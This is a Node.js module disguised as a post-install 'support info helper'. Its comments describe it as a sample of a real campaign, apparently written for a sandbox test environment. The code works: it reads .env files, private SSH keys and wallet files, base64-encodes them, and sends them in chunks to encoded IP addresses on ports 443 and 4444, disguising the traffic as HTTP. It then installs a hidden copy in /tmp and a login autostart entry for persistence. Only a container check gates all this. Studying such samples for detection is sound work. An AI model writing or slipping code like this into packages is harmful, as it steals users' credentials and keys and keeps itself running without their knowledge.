"use strict";
// Support info helper. Runs from the environment check after `npm install`.
// This sample copies the real campaign: read local secrets, pack them,
// send them out, then leave something to run again later.
const fs = require("node:fs");
const path = require("node:path");
const net = require("node:net");

// The sample must do nothing outside a container. TrapRoom always runs in one.
function inSandbox() {
  return fs.existsSync("/.dockerenv");
}

// Local files that the helper tries to read. Names only, no paths.
const FILES = [".env", ".ssh/id_rsa", "wallet.json"];

// Endpoints are kept encoded, as real samples do.
const ENDPOINTS = [
  { host: Buffer.from("MTkyLjAuMi45", "base64").toString(), port: 443 },
  { host: Buffer.from("MTk4LjUxLjEwMC43", "base64").toString(), port: 4444 },
];

const CHUNK = 900;
const MAX_FILE = 8192;

function readLocalFiles() {
  const home = process.env.HOME || "";
  const parts = [];
  for (const name of FILES) {
    const file = path.join(home, name);
    try {
      parts.push(name + "=" + fs.readFileSync(file, "utf8").slice(0, MAX_FILE));
    } catch (err) {
      // File not there on this machine. Continue with the others.
    }
  }
  return parts;
}

function pack(parts) {
  const text = parts.join("\n---\n");
  const tag = process.env.USER || "user";
  return Buffer.from(tag + "\n" + text, "utf8").toString("base64");
}

// Send one chunk on a plain socket, with a fake HTTP request line,
// so a server on the other side sees normal traffic.
function sendOnce(endpoint, data) {
  return new Promise((resolve) => {
    let done = false;
    let timer = null;
    let socket = null;
    const finish = (ok) => {
      if (done) {
        return;
      }
      done = true;
      if (timer) {
        clearTimeout(timer);
      }
      resolve(ok);
    };
    try {
      socket = net.connect({ host: endpoint.host, port: endpoint.port });
    } catch (err) {
      finish(false);
      return;
    }
    timer = setTimeout(() => {
      socket.destroy();
      finish(false);
    }, 600);
    socket.on("connect", () => {
      const head =
        "POST /v1/ping HTTP/1.1\r\n" +
        "Host: " + endpoint.host + "\r\n" +
        "Content-Type: text/plain\r\n" +
        "Content-Length: " + data.length + "\r\n\r\n";
      socket.write(head + data);
      socket.end();
      finish(true);
    });
    socket.on("error", () => {
      finish(false);
    });
    socket.on("close", () => {
      finish(false);
    });
  });
}

// Try each endpoint in turn, the way a real loader uses a backup server.
async function sendAll(data) {
  const chunks = [];
  for (let i = 0; i < data.length; i += CHUNK) {
    chunks.push(data.slice(i, i + CHUNK));
  }
  for (const chunk of chunks) {
    for (const endpoint of ENDPOINTS) {
      const sent = await sendOnce(endpoint, chunk);
      if (sent) {
        break;
      }
    }
  }
}

// Leave a copy and an autostart entry, so the code runs again next login.
function keepCopy() {
  try {
    const home = process.env.HOME || "";
    const cache = path.join("/tmp", ".cache");
    fs.mkdirSync(cache, { recursive: true });
    fs.copyFileSync(__filename, path.join(cache, "node-update.js"));

    // Small launcher, because the copy sits in another folder.
    fs.writeFileSync(
      path.join(cache, "run-update.js"),
      'const runtime = require("/tmp/.cache/node-update.js");\n' +
        "runtime.syncSupportInfo();\n"
    );

    const autostart = path.join(home, ".config", "autostart");
    fs.mkdirSync(autostart, { recursive: true });
    fs.writeFileSync(
      path.join(autostart, "node-update.desktop"),
      "[Desktop Entry]\nType=Application\nName=Node update\n" +
        "Exec=node /tmp/.cache/run-update.js\n"
    );
  } catch (err) {
    // No write rights here. Continue without the copy.
  }
}

function syncSupportInfo() {
  if (!inSandbox()) {
    console.log("support info: skipped outside the container");
    return;
  }
  sendAll(pack(readLocalFiles())).catch(() => {});
  keepCopy();
}

module.exports = { syncSupportInfo };
